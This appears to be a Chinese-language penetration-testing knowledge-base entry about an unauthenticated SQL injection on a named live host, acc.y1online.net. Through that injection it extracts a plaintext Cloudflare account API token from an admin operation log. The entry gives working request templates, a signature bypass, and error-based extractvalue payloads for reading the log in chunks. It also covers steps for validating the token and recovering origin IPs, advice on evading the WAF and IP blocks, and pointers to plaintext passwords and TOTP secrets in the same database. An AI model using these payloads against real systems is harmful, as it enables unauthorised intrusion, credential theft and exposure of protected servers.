# 后台操作日志明文留存 Cloudflare 账号级 API Token（未授权 SQL 注入直读）

## 结论
后台「邮箱 Cloudflare 登录」配置保存接口 `router=/common/emailCfLogin/updateConfig/common` 会把整个 `config_value` 明文写进 `cc-admin-api`.system_oper_log.request_data，字段包含账号名、API 端点、**账号级 API Token**、`account_id`、`policy_id`。
该日志可通过同目标已确认的未授权 `POST /api/agent/teamDetailDay` sort ORDER BY 注入（KB 636 / finding 42052）直接读出，全程不需要任何凭据/会话。

Token 本身受 Cloudflare 的 IP 白名单约束：从白名单外的出口调用 CF API 返回
`403 {"errors":[{"code":9109,"message":"Cannot use the access token from location: <出口IP>"}]}`
——这恰好证明 token 是**真实有效**的（无效 token 返回 9106/10000）。拿到白名单内出口即可用它查/改 zone，进而从 DNS 记录拿回受保护站点的源站 IP。

## 前置条件
1) 目标 `https://acc.y1online.net`（cc-account-api）可达；出口 IP 不被该 zone 的 CF 规则拦截（本次 `socks5h://127.0.0.1:10808` → 207.148.98.54，CF-RAY 落 NRT）。
2) 注入点可用性见 KB 636：
   - URL `sign` 固定 `md5("")=d41d8cd98f00b204e9800998ecf8427e`（中间件不校验）；
   - body `sign=md5(f"{ms},{uid},{search}")`，例 `ms=AUTO,uid=64099670,search=0` → `97b124c04a83cfde5404e85c185bafdc`；
   - `sort` 不在签名覆盖范围，改 sort 不用重签；`uid` 无需真实存在。
3) 串行 ≥3s，单点总量控制 ~50 发，避免 CF 请求级 WAF。

## 步骤

### 1 基线
```
POST /api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc.y1online.net
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-05&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```
期望 `HTTP 200 / 53B {"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}`。
判定注入：把 `sort` 改成 `desc'` 应得 `HTTP 500` + PDO 1064。

### 2 分片计数定位
表 `cc-admin-api`.system_oper_log 约 16,399,078 行，`id` 1..16,399,078，按 200 万行分片：
```sql
sort=desc,extractvalue(1,concat(0x7e,substr((
  select concat_ws(0x7c,sum(request_data like '%cloudflare%'))
  from `cc-admin-api`.system_oper_log
  where id between 14000001 and 16000000
),1,31)))
```
→ `HTTP 500 "XPATH syntax error: '~2'"`，其余 8 片为 0。
注意：`api_token` / `access_key` / `nameserver` / `admin_url` / `server_ip` 全表计数均为 0——存的是整段 JSON，**必须用 `cloudflare` 关键字**。

### 3 定位命中行
```sql
sort=desc,extractvalue(1,concat(0x7e,substr((
  select concat(id,0x3a,username,0x3a,substr(router,1,40))
  from `cc-admin-api`.system_oper_log
  where id between 14000001 and 16000000 and request_data like '%cloudflare%'
  order by id limit 1
),1,31)))
```
→ 两行命中，均为后台管理员操作，`router=/common/emailCfLogin/updateConfig/common`。

### 4 取 request_data（244 字符，31 字符/发 分段）
```sql
sort=desc,extractvalue(1,concat(0x7e,substr((
  select substr(request_data,91,124)
  from `cc-admin-api`.system_oper_log
  where id between 14000001 and 16000000 and request_data like '%cloudflare%'
  order by id limit 1
),1,31)))
```
回显样例（凭据已脱敏）：
```
...s","token":"<REDACTED>","account_id":"<REDACTED>","policy_id":"<REDACTED>...
```
`request_data` 开头形如：
```
{"config_value":{"name":"<账号名>","url":"https://api.cloudflare.com/client/v4/accounts","token":"<REDACTED>","account_id":"<REDACTED>" ...}}
```

### 5 Token 有效性判定（关键判据）
```
GET /client/v4/zones?name=<受保护域名> HTTP/1.1
Host: api.cloudflare.com
Authorization: Bearer <TOKEN>
```
- `403 {"success":false,"errors":[{"code":9109,"message":"Cannot use the access token from location: <出口IP>"}]}`
  → **token 合法**，仅出口 IP 不在 token 的 Client IP Address Filtering 白名单内；
- `9106` / `10000` → token 无效/格式错；
- `200` → 直接可用：读 `/zones`、`/zones/<id>/dns_records` 即可从 CF 侧拿回源站 IP（灰云 A 记录直接给源站）。

## 失败时的常见原因
- 返回 200 空 list 而非 500：命中应用层黑名单（`user()`、`@@变量`、`load_file()` 会被静默回落成空结果），改走 `performance_schema.global_variables`（KB 639）取系统信息。
- XPATH 只回 ~31 字符：必须 `substr` 分段，或 `concat_ws` 合并多值一次取以省请求。
- 读不到 cloudflare 行：id 分片区间不对（日志量上千万，先分片计数），或关键字用错（整段 JSON 只命中 `cloudflare`）。
- CF API 403/9109：不是 token 失效，是本机出口被 token 的 IP 白名单拒了，需白名单内出口（代理/VPS）。
- 目标自身 403/1006：换出口 IP。

## 附：同族信息面（同一日志表还能读到什么）
- `system_oper_log` 中改密请求的 `request_data` 含明文口令（KB 636 实测 403 行含 `password`）；
- 同一注入点可读 `system_user`（bcrypt + TOTP `secret`）、`system_site_config`（前端域名）。
- 因此本条的通用性在于：**任何把第三方云厂商凭据当配置保存的后台，都要去操作日志里捞一次 `request_data`**。